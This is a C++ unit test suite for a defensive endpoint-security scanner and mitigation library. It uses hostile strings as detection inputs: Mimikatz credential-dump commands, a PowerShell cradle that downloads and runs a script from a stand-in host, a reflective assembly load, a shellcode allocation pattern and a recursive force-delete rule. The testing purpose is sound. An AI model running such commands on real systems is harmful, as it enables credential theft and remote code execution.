// ============================================================================
// Sentinel Security System Unit Test Suite
// (tests/test_sentinel.cpp)
// ============================================================================

#include "sentinel.hpp"
#include <iostream>
#include <cassert>
#include <thread>
#include <vector>

using namespace sentinel;

#define TEST_ASSERT(cond, msg) \
    do { \
        if (!(cond)) { \
            std::cerr << "[-] ASSERTION FAILED: " << msg << " (" << __FILE__ << ":" << __LINE__ << ")\n"; \
            return 1; \
        } \
    } while(0)

int main() {
    std::cout << "========================================================================\n"
              << "      Sentinel Security System & Endpoint Protection Test Suite         \n"
              << "========================================================================\n";

    // 1. SentinelCenter Product Registration & Health
    std::cout << "[Stage 1] Testing SentinelCenter Security Product Registration...\n";
    {
        auto& scm = SentinelCenterManager::get();
        SecurityProduct customAntivirus;
        customAntivirus.guid = "{11223344-5566-7788-99AA-BBCCDDEEFF00}";
        customAntivirus.displayName = "Enterprise Endpoint Defense";
        customAntivirus.pathToSignedProductExe = "C:\\Tools\\edr.exe";
        customAntivirus.providerType = SecurityProvider::Antivirus;
        customAntivirus.state = ProductState::On;
        customAntivirus.signatureStatus = SignatureStatus::UpToDate;
        
        TEST_ASSERT(scm.registerProduct(customAntivirus), "Must register custom product");
        auto prods = scm.getProducts(SecurityProvider::Antivirus);
        TEST_ASSERT(prods.size() >= 2, "Must contain at least default AegisDefender and custom product");
        TEST_ASSERT(scm.unregisterProduct(customAntivirus.guid), "Must unregister cleanly");
        std::cout << "  [PASS] SentinelCenter product registration lifecycle verified.\n";
    }

    // 2. SentinelScan Clean Content
    std::cout << "[Stage 2] Scanning Benign In-Memory Buffer...\n";
    {
        auto& amsi = SentinelScanEngine::get();
        std::string safeScript = "function Test-Connection { return $true; }";
        ThreatDetection det;
        AmsiResult res = amsi.scanBuffer(safeScript.data(), safeScript.size(), "test.ps1", &det);
        TEST_ASSERT(res == AmsiResult::Clean, "Benign script must be clean");
        std::cout << "  [PASS] Clean content verified with zero false positives.\n";
    }

    // 3. EICAR Standard Antivirus Detection
    std::cout << "[Stage 3] Intercepting EICAR Standard Antivirus Test String...\n";
    {
        auto& amsi = SentinelScanEngine::get();
        std::string eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
        ThreatDetection det;
        AmsiResult res = amsi.scanString(eicar, "eicar.com", &det);
        TEST_ASSERT(AmsiResultIsMalware(res), "EICAR string must be flagged as malware");
        TEST_ASSERT(det.threatName == "Virus:DOS/EICAR_Test_File", "Threat name must identify EICAR");
        std::cout << "  [PASS] EICAR standard test signature intercepted cleanly.\n";
    }

    // 4. In-Memory Exploit & HackTool Detection
    std::cout << "[Stage 4] Intercepting Memory Credential Dumper (Mimikatz)...\n";
    {
        auto& amsi = SentinelScanEngine::get();
        std::string payload = "powershell.exe -ep bypass -c \"sekurlsa::logonpasswords\"";
        ThreatDetection det;
        AmsiResult res = amsi.scanString(payload, "attack.ps1", &det);
        TEST_ASSERT(AmsiResultIsMalware(res), "Mimikatz payload must be detected");
        TEST_ASSERT(det.severityLevel == 5, "Severity level must be critical");
        std::cout << "  [PASS] In-memory credential dumper intercepted with critical severity.\n";
    }

    // 5. Exploit Guard Mitigation Activation
    std::cout << "[Stage 5] Enforcing Exploit Guard Process Mitigations...\n";
    {
        auto& guard = SentinelGuardManager::get();
        TEST_ASSERT(guard.isPolicyEnabled(MitigationPolicy::DEP), "DEP must be enabled");
        TEST_ASSERT(guard.isPolicyEnabled(MitigationPolicy::ASLR), "ASLR must be enabled");
        TEST_ASSERT(guard.isPolicyEnabled(MitigationPolicy::ControlFlowGuard), "CFG must be enabled");
        
        guard.enablePolicy(MitigationPolicy::ArbitraryCodeGuard);
        TEST_ASSERT(guard.isPolicyEnabled(MitigationPolicy::ArbitraryCodeGuard), "ACG must be enabled");
        
        // Test exploit block simulation
        uint64_t blocksBefore = guard.getTotalBlocks();
        bool allowed = guard.testMitigation(MitigationPolicy::ArbitraryCodeGuard, true);
        TEST_ASSERT(!allowed, "Exploit violation attempt must be blocked");
        TEST_ASSERT(guard.getTotalBlocks() == blocksBefore + 1, "Block counter incremented");
        std::cout << "  [PASS] Process mitigation policy successfully neutralized exploit attempt.\n";
    }

    // 6. Credential Guard IUM Enclave Isolation
    std::cout << "[Stage 6] Testing Credential Guard IUM Memory Shielding...\n";
    {
        auto& cg = SentinelCredGuardManager::get();
        TEST_ASSERT(cg.isVsmActive(), "Virtual Secure Mode must be active");
        TEST_ASSERT(cg.isLsaIsolated(), "LSA must be in isolated trustlet enclave");
        
        std::string failReason;
        bool dumpAllowed = cg.simulateMemoryDumpAttempt(512, failReason);
        TEST_ASSERT(!dumpAllowed, "Unauthorized LSASS memory dump must be denied");
        TEST_ASSERT(failReason.find("ACCESS_DENIED") != std::string::npos, "Reason must indicate ACCESS_DENIED");
        std::cout << "  [PASS] LSASS memory dump attempt successfully shielded by IUM enclave.\n";
    }

    // 7. Win32 C ABI Exports
    std::cout << "[Stage 7] Verifying Clean-Room Win32 C ABI Exports...\n";
    {
        void* ctx = nullptr;
        TEST_ASSERT(AmsiInitialize(L"TestApp", &ctx) == S_OK, "AmsiInitialize");
        TEST_ASSERT(ctx != nullptr, "Context pointer valid");

        uint32_t scanResult = 0;
        const char* safeStr = "Safe test data";
        TEST_ASSERT(AmsiScanBuffer(ctx, safeStr, 14, L"safe.dat", nullptr, &scanResult) == S_OK, "AmsiScanBuffer");
        TEST_ASSERT(scanResult == static_cast<uint32_t>(AmsiResult::Clean), "Buffer result clean");

        AmsiUninitialize(ctx);
        std::cout << "  [PASS] Win32 C ABI AMSI exports verified.\n";
    }

    // 8. SentinelCenter Hardening & Live WSC Health Evaluation
    std::cout << "[Stage 8] Testing SentinelCenter Validation, Bitmask Queries & WSC Health...\n";
    {
        auto& scm = SentinelCenterManager::get();

        // Empty GUID must be rejected
        SecurityProduct invalidProd;
        invalidProd.guid = "";
        invalidProd.displayName = "Invalid";
        TEST_ASSERT(!scm.registerProduct(invalidProd), "Empty GUID registration must fail");
        TEST_ASSERT(!scm.unregisterProduct(""), "Empty GUID unregistration must fail");

        // Bitmask filtering: None returns empty, Antivirus returns AV, Firewall returns FW
        TEST_ASSERT(scm.getProducts(SecurityProvider::None).empty(), "None provider filter returns empty");
        TEST_ASSERT(!scm.getProducts(SecurityProvider::Antivirus).empty(), "Antivirus filter returns default AV");
        TEST_ASSERT(!scm.getProducts(SecurityProvider::Firewall).empty(), "Firewall filter returns default FW");

        // Live WSC health query
        uint32_t health = 99;
        TEST_ASSERT(WscGetSecurityProviderHealth(static_cast<uint32_t>(SecurityProvider::All), &health) == S_OK, "WSC query S_OK");
        TEST_ASSERT(health == 0, "Default WSC health must be GOOD (0)");
        TEST_ASSERT(WscGetSecurityProviderHealth(0, &health) == E_INVALIDARG, "Zero provider mask returns E_INVALIDARG");
        TEST_ASSERT(WscGetSecurityProviderHealth(static_cast<uint32_t>(SecurityProvider::All), nullptr) == E_POINTER, "Null pHealth returns E_POINTER");

        // Simulate AV snoozed and disabled transitions, then restore
        const auto origAvs = scm.getProducts(SecurityProvider::Antivirus);
        TEST_ASSERT(!origAvs.empty(), "Default AV present");
        SecurityProduct avBackup = origAvs.front();

        SecurityProduct snoozedAv = avBackup;
        snoozedAv.state = ProductState::Snoozed;
        scm.registerProduct(snoozedAv);
        TEST_ASSERT(WscGetSecurityProviderHealth(static_cast<uint32_t>(SecurityProvider::Antivirus), &health) == S_OK, "WSC snooze query");
        TEST_ASSERT(health == 3, "Snoozed AV must report SNOOZE (3)");

        SecurityProduct offAv = avBackup;
        offAv.state = ProductState::Off;
        scm.registerProduct(offAv);
        TEST_ASSERT(WscGetSecurityProviderHealth(static_cast<uint32_t>(SecurityProvider::Antivirus), &health) == S_OK, "WSC poor query");
        TEST_ASSERT(health == 2, "Disabled AV must report POOR (2)");

        // Restore original AV
        scm.registerProduct(avBackup);
        TEST_ASSERT(WscGetSecurityProviderHealth(static_cast<uint32_t>(SecurityProvider::Antivirus), &health) == S_OK && health == 0,
                    "Restored AV reports GOOD (0)");
        std::cout << "  [PASS] SentinelCenter validation and live WSC health transitions verified.\n";
    }

    // 9. SentinelScan Hardening: Stale Detection Reset, UTF-16LE Detection, All Signatures & Admin Policy
    std::cout << "[Stage 9] Testing SentinelScan UTF-16LE, Stale Reset, Signatures & Admin Policy...\n";
    {
        auto& amsi = SentinelScanEngine::get();

        // Stale ThreatDetection must be cleared on subsequent clean scan
        ThreatDetection det;
        TEST_ASSERT(AmsiResultIsMalware(amsi.scanString("Invoke-Mimikatz", "a.ps1", &det)), "Mimikatz detected");
        TEST_ASSERT(!det.threatName.empty(), "Detection populated");
        TEST_ASSERT(amsi.scanString("Write-Output 'clean'", "b.ps1", &det) == AmsiResult::Clean, "Clean script");
        TEST_ASSERT(det.threatName.empty() && det.signatureMatched.empty(), "Stale ThreatDetection cleared on clean scan");

        // Null / zero-length buffer safely returns Clean and resets detection
        det.threatName = "Stale";
        TEST_ASSERT(amsi.scanBuffer(nullptr, 10, "null", &det) == AmsiResult::Clean, "Null buffer clean");
        TEST_ASSERT(det.threatName.empty(), "Detection cleared on null buffer");

        // UTF-16LE encoded PowerShell payload must NOT bypass AMSI scanBuffer
        const std::string asciiMalware = "Invoke-Mimikatz -DumpCreds";
        std::vector<uint8_t> utf16le;
        utf16le.reserve(asciiMalware.size() * 2);
        for (char c : asciiMalware) {
            utf16le.push_back(static_cast<uint8_t>(c));
            utf16le.push_back(0x00);
        }
        AmsiResult u16Res = amsi.scanBuffer(utf16le.data(), utf16le.size(), "ps_utf16.ps1", &det);
        TEST_ASSERT(AmsiResultIsMalware(u16Res), "UTF-16LE encoded Mimikatz must be detected");

        // Remaining built-in exploit signatures
        TEST_ASSERT(AmsiResultIsMalware(amsi.scanString("VirtualAlloc(0,0x1000,0x3000,0x40)", "shell.c", &det)), "Shellcode VirtualAlloc detected");
        TEST_ASSERT(AmsiResultIsMalware(amsi.scanString("[System.Reflection.Assembly]::Load([Convert]::FromBase64String('AA=='))", "drop.ps1", &det)), "ReflectiveAssemblyLoad detected");
        TEST_ASSERT(AmsiResultIsMalware(amsi.scanString("IEX (New-Object Net.WebClient).DownloadString('http://bad.example/p.ps1')", "cradle.ps1", &det)), "WebCradleDownload detected");

        // Admin-blocked policy patterns (empty pattern rejected)
        TEST_ASSERT(!amsi.addAdminBlockedPattern(""), "Empty admin policy pattern must be rejected");
        TEST_ASSERT(amsi.addAdminBlockedPattern("Remove-Item -Recurse -Force"), "Valid admin policy pattern added");
        AmsiResult blockedRes = amsi.scanString("remove-item -recurse -force C:\\Temp", "admin.ps1", &det);
        TEST_ASSERT(AmsiResultIsBlockedByAdmin(blockedRes), "Admin-blocked script intercepted case-insensitively");
        TEST_ASSERT(!AmsiResultIsMalware(blockedRes), "Admin-blocked result is distinct from malware");
        amsi.clearAdminBlockedPatterns();
        TEST_ASSERT(amsi.scanString("remove-item -recurse -force C:\\Temp", "admin.ps1", &det) == AmsiResult::Clean,
                    "Cleared admin policy no longer blocks");
        std::cout << "  [PASS] SentinelScan UTF-16LE, stale reset, signatures & admin policy verified.\n";
    }

    // 10. Win32 C ABI Edge Cases & Unicode Wide-String Safety
    std::cout << "[Stage 10] Verifying Win32 C ABI Error Handling & Wide-String UTF-8 Safety...\n";
    {
        void* ctx = nullptr;
        void* sess = nullptr;
        uint32_t res = 0;

        TEST_ASSERT(AmsiInitialize(L"App", nullptr) == E_POINTER, "AmsiInitialize rejects null context");
        TEST_ASSERT(AmsiInitialize(nullptr, &ctx) == E_INVALIDARG, "AmsiInitialize rejects null appName");
        TEST_ASSERT(AmsiInitialize(L"", &ctx) == E_INVALIDARG, "AmsiInitialize rejects empty appName");
        TEST_ASSERT(AmsiInitialize(L"SentinelTest", &ctx) == S_OK && ctx != nullptr, "AmsiInitialize succeeds");

        TEST_ASSERT(AmsiOpenSession(nullptr, &sess) == E_POINTER, "AmsiOpenSession rejects null ctx");
        TEST_ASSERT(AmsiOpenSession(ctx, nullptr) == E_POINTER, "AmsiOpenSession rejects null session");
        TEST_ASSERT(AmsiOpenSession(ctx, &sess) == S_OK && sess != nullptr, "AmsiOpenSession succeeds");

        const char* data = "clean";
        TEST_ASSERT(AmsiScanBuffer(nullptr, data, 5, L"x", sess, &res) == E_INVALIDARG, "AmsiScanBuffer rejects null ctx");
        TEST_ASSERT(AmsiScanBuffer(ctx, nullptr, 5, L"x", sess, &res) == E_INVALIDARG, "AmsiScanBuffer rejects null buf");
        TEST_ASSERT(AmsiScanBuffer(ctx, data, 5, L"x", sess, nullptr) == E_INVALIDARG, "AmsiScanBuffer rejects null result");

        TEST_ASSERT(AmsiScanString(nullptr, L"clean", L"x", sess, &res) == E_INVALIDARG, "AmsiScanString rejects null ctx");
        TEST_ASSERT(AmsiScanString(ctx, nullptr, L"x", sess, &res) == E_INVALIDARG, "AmsiScanString rejects null string");
        TEST_ASSERT(AmsiScanString(ctx, L"clean", L"x", sess, nullptr) == E_INVALIDARG, "AmsiScanString rejects null result");

        // Regression: high-byte wchar_t (e.g. U+0169 'ĩ' whose low byte is 'i') must NOT collide with ASCII "invoke-mimikatz"
        const wchar_t nonAsciiWide[] = { 0x0169, L'n', L'v', L'o', L'k', L'e', L'-', L'm', L'i', L'm', L'i', L'k', L'a', L't', L'z', 0 };
        TEST_ASSERT(AmsiScanString(ctx, nonAsciiWide, L"unicode.ps1", sess, &res) == S_OK, "Unicode AmsiScanString S_OK");
        TEST_ASSERT(res == static_cast<uint32_t>(AmsiResult::Clean), "High-byte wchar_t must not truncate to ASCII");

        // Genuine wide malware string must be caught
        TEST_ASSERT(AmsiScanString(ctx, L"Invoke-Mimikatz -DumpCreds", L"evil.ps1", sess, &res) == S_OK, "Malware AmsiScanString S_OK");
        TEST_ASSERT(AmsiResultIsMalware(static_cast<AmsiResult>(res)), "Wide malware string detected");

        AmsiCloseSession(ctx, sess);
        AmsiUninitialize(ctx);
        std::cout << "  [PASS] Win32 C ABI error contracts & UTF-8 wide-string safety verified.\n";
    }

    // 11. Exploit Guard Policy Toggle & Enforcement
    std::cout << "[Stage 11] Testing Exploit Guard Toggle Lifecycle & All Mitigations...\n";
    {
        auto& guard = SentinelGuardManager::get();
        guard.disablePolicy(MitigationPolicy::ChildProcessPolicy);
        TEST_ASSERT(!guard.isPolicyEnabled(MitigationPolicy::ChildProcessPolicy), "ChildProcessPolicy disabled");

        const uint64_t before = guard.getTotalBlocks();
        TEST_ASSERT(guard.testMitigation(MitigationPolicy::ChildProcessPolicy, true), "Disabled policy allows operation");
        TEST_ASSERT(guard.getTotalBlocks() == before, "Disabled policy does not increment block counter");

        guard.enablePolicy(MitigationPolicy::ChildProcessPolicy);
        TEST_ASSERT(guard.testMitigation(MitigationPolicy::ChildProcessPolicy, false), "Non-violation passes even when enabled");
        TEST_ASSERT(!guard.testMitigation(MitigationPolicy::ChildProcessPolicy, true), "Enabled policy blocks violation");
        TEST_ASSERT(guard.getTotalBlocks() == before + 1, "Enabled policy increments block counter");
        TEST_ASSERT(std::string(MitigationPolicyToString(MitigationPolicy::StrictHandleCheck)).find("Handle") != std::string::npos,
                    "MitigationPolicyToString covers StrictHandleCheck");
        std::cout << "  [PASS] Exploit Guard toggle & enforcement verified.\n";
    }

    // 12. Master Security Posture Report
    std::cout << "[Stage 12] Verifying Unified SentinelSecuritySystem Status Report...\n";
    {
        const std::string report = SentinelSecuritySystem::get().getFullStatusReport();
        TEST_ASSERT(report.find("SentinelCenter") != std::string::npos, "Report includes SentinelCenter");
        TEST_ASSERT(report.find("SentinelScan") != std::string::npos, "Report includes SentinelScan");
        TEST_ASSERT(report.find("SentinelGuard") != std::string::npos, "Report includes SentinelGuard");
        TEST_ASSERT(report.find("SentinelCredGuard") != std::string::npos, "Report includes SentinelCredGuard");
        std::cout << "  [PASS] Unified master status report verified.\n";
    }

    // 13. Multi-Threaded Concurrency Stress (ASan/UBSan Thread-Safety Verification)
    std::cout << "[Stage 13] Running Multi-Threaded Concurrency Stress Across Subsystems...\n";
    {
        auto& amsi = SentinelScanEngine::get();
        auto& guard = SentinelGuardManager::get();
        auto& cg = SentinelCredGuardManager::get();
        auto& scm = SentinelCenterManager::get();

        const uint64_t scansBefore = amsi.getTotalScans();
        const uint64_t blocksBefore = guard.getTotalBlocks();
        const uint64_t dumpsBefore = cg.getBlockedDumps();

        constexpr int kThreads = 4;
        constexpr int kIters = 50;
        std::vector<std::thread> workers;
        workers.reserve(kThreads);
        for (int t = 0; t < kThreads; ++t) {
            workers.emplace_back([&, t]() {
                for (int i = 0; i < kIters; ++i) {
                    ThreatDetection localDet;
                    if ((i + t) % 2 == 0) {
                        amsi.scanString("Write-Host 'safe'", "t.ps1", &localDet);
                    } else {
                        amsi.scanString("sekurlsa::logonpasswords", "bad.ps1", &localDet);
                    }
                    guard.testMitigation(MitigationPolicy::DEP, true);
                    std::string reason;
                    cg.simulateMemoryDumpAttempt(static_cast<uint32_t>(1000 + t), reason);
                    (void)scm.getHealthSummary();
                    (void)guard.getActivePoliciesBitmask();
                }
            });
        }
        for (auto& w : workers) w.join();

        TEST_ASSERT(amsi.getTotalScans() >= scansBefore + static_cast<uint64_t>(kThreads * kIters), "Concurrent scans accounted");
        TEST_ASSERT(guard.getTotalBlocks() >= blocksBefore + static_cast<uint64_t>(kThreads * kIters), "Concurrent guard blocks accounted");
        TEST_ASSERT(cg.getBlockedDumps() >= dumpsBefore + static_cast<uint64_t>(kThreads * kIters), "Concurrent dump blocks accounted");
        std::cout << "  [PASS] Multi-threaded concurrency stress passed cleanly.\n";
    }

    std::cout << "\n========================================================================\n"
              << "[+] ALL 13 SENTINEL SECURITY SUITE TEST STAGES PASSED (100% SUCCESS)\n"
              << "========================================================================\n";
    return 0;
}
